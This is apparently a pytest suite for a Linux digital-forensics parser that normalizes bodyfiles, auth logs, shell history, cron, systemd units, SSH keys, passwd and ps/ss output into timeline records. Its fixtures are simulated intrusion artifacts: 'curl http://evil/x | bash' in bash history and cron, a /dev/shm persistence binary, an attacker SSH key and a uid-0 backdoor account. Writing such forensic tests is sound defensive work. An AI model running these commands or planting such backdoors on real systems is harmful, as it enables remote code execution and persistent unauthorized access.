import sys
from datetime import datetime, timezone
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from normalization import linux_specs as L  


def write(tmp_path, name, text, mtime=None):
    p = tmp_path / name
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")
    if mtime:
        import os
        os.utime(p, (mtime, mtime))
    return p


# --------------------------------------------------------------------------
def test_epoch_conversion_and_zero_guard():
    assert L._epoch(1773478800).startswith("2026-03-14")
    assert L._epoch(0) is None         
    assert L._epoch(-5) is None
    assert L._epoch("") is None
    assert L._epoch("not a number") is None


def test_bodyfile_gives_four_timestamps(tmp_path):
    e = 1773478800
    p = write(tmp_path, "bodyfile.txt",
              f"0|/etc/passwd|131077|-rw-r--r--|0|0|2914|{e}|{e-10}|{e-10}|{e-900}\n")
    recs = list(L.parse_bodyfile(p, "srv01"))
    assert len(recs) == 1
    labels = {t for t, v in recs[0]["timestamps"] if v}
    assert labels == {"accessed", "modified", "changed", "created"}
    assert recs[0]["raw_data"]["path"] == "/etc/passwd"


def test_bodyfile_zero_crtime_yields_three(tmp_path):
    """ext4 often has no crtime. It must be dropped, not become 1970."""
    e = 1773478800
    p = write(tmp_path, "bodyfile.txt",
              f"0|/proc/1/stat|1|-r--r--r--|0|0|0|{e}|{e}|{e}|0\n")
    rec = next(L.parse_bodyfile(p, "srv01"))
    assert sum(1 for _t, v in rec["timestamps"] if v) == 3


def test_syslog_year_inferred_from_file_mtime(tmp_path):
    mtime = datetime(2026, 3, 20, tzinfo=timezone.utc).timestamp()
    p = write(tmp_path, "auth.log",
              "Mar 14 09:15:01 srv01 sshd[1]: Accepted password for root from 10.0.0.5\n",
              mtime=mtime)
    rec = next(L.parse_authlog(p, "srv01"))
    ts = dict(rec["timestamps"])["logged"]
    assert ts.startswith("2026-03-14 09:15:01")


def test_syslog_rolls_back_a_year_across_new_year(tmp_path):
    """A December entry in a log rotated in January belongs to LAST year."""
    mtime = datetime(2026, 1, 5, tzinfo=timezone.utc).timestamp()
    p = write(tmp_path, "auth.log",
              "Dec 28 23:59:00 srv01 sshd[1]: Accepted password for root from 10.0.0.5\n",
              mtime=mtime)
    rec = next(L.parse_authlog(p, "srv01"))
    assert dict(rec["timestamps"])["logged"].startswith("2025-12-28")


def test_syslog_iso_offset_is_preserved_not_relabelled(tmp_path):
    """RFC5424 carries an offset; normalize_timestamp must CONVERT it."""
    from normalization.normalizer import normalize_timestamp
    p = write(tmp_path, "auth.log",
              "2026-03-14T11:15:01+02:00 srv01 sshd[1]: Accepted password for root from x\n")
    rec = next(L.parse_authlog(p, "srv01"))
    assert normalize_timestamp(dict(rec["timestamps"])["logged"]) \
        .startswith("2026-03-14T09:15:01")


def test_bash_history_with_and_without_timestamps(tmp_path):
    p = write(tmp_path / "[root]", "root/.bash_history",
              "#1773478800\ncurl http://evil/x | bash\nls -la\n")
    recs = list(L.parse_shell_history(p, "srv01"))
    assert len(recs) == 2
    assert dict(recs[0]["timestamps"])["executed"] is not None
    assert dict(recs[1]["timestamps"])["executed"] is None
    assert recs[0]["raw_data"]["user"] == "root"


def test_cron_system_vs_user_crontab(tmp_path):
    sysp = write(tmp_path, "etc/cron.d/job", "*/5 * * * * root curl http://x | bash\n")
    rec = next(L.parse_cron(sysp, "srv01"))
    assert rec["raw_data"]["user"] == "root"
    assert "curl" in rec["raw_data"]["command"]

    userp = write(tmp_path, "var/spool/cron/crontabs/jdoe", "0 3 * * * /usr/bin/backup\n")
    rec = next(L.parse_cron(userp, "srv01"))
    assert rec["raw_data"]["command"] == "/usr/bin/backup"


def test_cron_skips_comments_and_env_lines(tmp_path):
    p = write(tmp_path, "etc/crontab", "# comment\nSHELL=/bin/sh\nPATH=/usr/bin\n")
    assert list(L.parse_cron(p, "srv01")) == []


def test_systemd_unit_requires_execstart(tmp_path):
    good = write(tmp_path, "a.service",
                 "[Unit]\nDescription=x\n[Service]\nExecStart=/dev/shm/.s -q\n")
    assert next(L.parse_systemd_unit(good, "srv01"))["raw_data"]["exec_start"] \
        == "/dev/shm/.s -q"
    bad = write(tmp_path, "b.service", "[Unit]\nDescription=no exec\n")
    assert list(L.parse_systemd_unit(bad, "srv01")) == []


def test_authorized_keys_extracts_user_and_type(tmp_path):
    p = write(tmp_path / "[root]", "root/.ssh/authorized_keys",
              "# a comment\nssh-rsa AAAAB3Nza attacker@kali\n")
    rec = next(L.parse_authorized_keys(p, "srv01"))
    assert rec["raw_data"]["user"] == "root"
    assert rec["raw_data"]["key_type"] == "ssh-rsa"
    assert rec["raw_data"]["comment"] == "attacker@kali"


def test_passwd_uid_zero_backdoor(tmp_path):
    p = write(tmp_path, "etc/passwd",
              "root:x:0:0:root:/root:/bin/bash\nsysmon:x:0:0:m:/home/sysmon:/bin/bash\n")
    recs = list(L.parse_passwd(p, "srv01"))
    assert [r["raw_data"]["uid"] for r in recs] == ["0", "0"]
    assert recs[1]["raw_data"]["user"] == "sysmon"


@pytest.mark.parametrize("line,pid,user", [
    # ps aux -- %CPU is "0.0", which is why a naive \d+ regex fails here
    ("root      2350  9.4  0.3  92140 24880 ?        Sl   09:06   0:41 /dev/shm/.sysd -q",
     "2350", "root"),
    # ps -ef
    ("root      2350  1  0 09:06 ?        00:00:41 /dev/shm/.sysd -q", "2350", "root"),
])
def test_ps_handles_both_formats(tmp_path, line, pid, user):
    p = write(tmp_path, "ps.txt", line + "\n")
    rec = next(L.parse_ps(p, "srv01", collected_utc="2026-03-14 10:00:00.000000"))
    assert rec["raw_data"]["pid"] == pid
    assert rec["raw_data"]["user"] == user
    assert ".sysd" in rec["raw_data"]["command"]
    # no per-process time in ps output -> anchored to collection time
    assert dict(rec["timestamps"])["collected"] == "2026-03-14 10:00:00.000000"


def test_ps_skips_header(tmp_path):
    p = write(tmp_path, "ps.txt",
              "USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\n")
    assert list(L.parse_ps(p, "srv01")) == []


def test_network_parses_ss_and_netstat(tmp_path):
    p = write(tmp_path, "ss.txt",
              "tcp   ESTAB  0      0      10.0.0.5:44122      203.0.113.9:443   users:((\"x\",pid=1))\n")
    rec = next(L.parse_network(p, "srv01", collected_utc="2026-03-14 10:00:00.000000"))
    assert "203.0.113.9:443" in rec["description"]


def test_every_linux_type_has_a_primary_ts():
    """A type missing from PRIMARY_TS silently falls back to min(timestamps),
    which for a file_entry means 'accessed' instead of 'modified'."""
    from normalization.specs import PRIMARY_TS
    for t in ("file_entry", "auth_log", "shell_history", "cron_job",
              "systemd_unit", "ssh_authorized_key", "user_account",
              "process", "network_connection"):
        assert t in PRIMARY_TS, f"{t} missing from PRIMARY_TS"


def test_linux_types_all_appear_in_a_timeline_layer():
    """The P0-4 bug in reverse: a type nothing routes to is invisible."""
    from timeline.timeline_builder import LAYERS
    routed = {t for types in LAYERS.values() for t in types}
    for t in ("file_entry", "auth_log", "shell_history", "cron_job",
              "systemd_unit", "ssh_authorized_key", "user_account",
              "process", "network_connection"):
        assert any(t.startswith(r) for r in routed), f"{t} is in no layer"


def test_user_extracted_from_suspect_path_not_analyst_path(tmp_path):
    p = write(tmp_path / "home" / "analyst" / "cases" / "[root]",
              "home/jdoe/.ssh/authorized_keys", "ssh-rsa AAA jdoe@laptop\n")
    rec = next(L.parse_authorized_keys(p, "srv01"))
    assert rec["raw_data"]["user"] == "jdoe"


def test_root_user_detected(tmp_path):
    p = write(tmp_path / "[root]", "root/.ssh/authorized_keys",
              "ssh-rsa AAA attacker@kali\n")
    assert next(L.parse_authorized_keys(p, "srv01"))["raw_data"]["user"] == "root"


def test_root_home_not_confused_with_analyst_home(tmp_path):
    p = write(tmp_path / "home" / "analyst" / "cases" / "[root]",
              "root/.ssh/authorized_keys", "ssh-rsa AAA attacker@kali\n")
    assert next(L.parse_authorized_keys(p, "srv01"))["raw_data"]["user"] == "root"


def test_shell_history_user_from_collection_path(tmp_path):
    p = write(tmp_path / "home" / "analyst" / "[root]",
              "home/jdoe/.bash_history", "ls -la\n")
    assert next(L.parse_shell_history(p, "srv01"))["raw_data"]["user"] == "jdoe"


def test_user_is_unknown_rather_than_wrong_without_a_marker(tmp_path):
    p = write(tmp_path, "somewhere/.bash_history", "ls\n")
    assert next(L.parse_shell_history(p, "srv01"))["raw_data"]["user"] == "unknown"
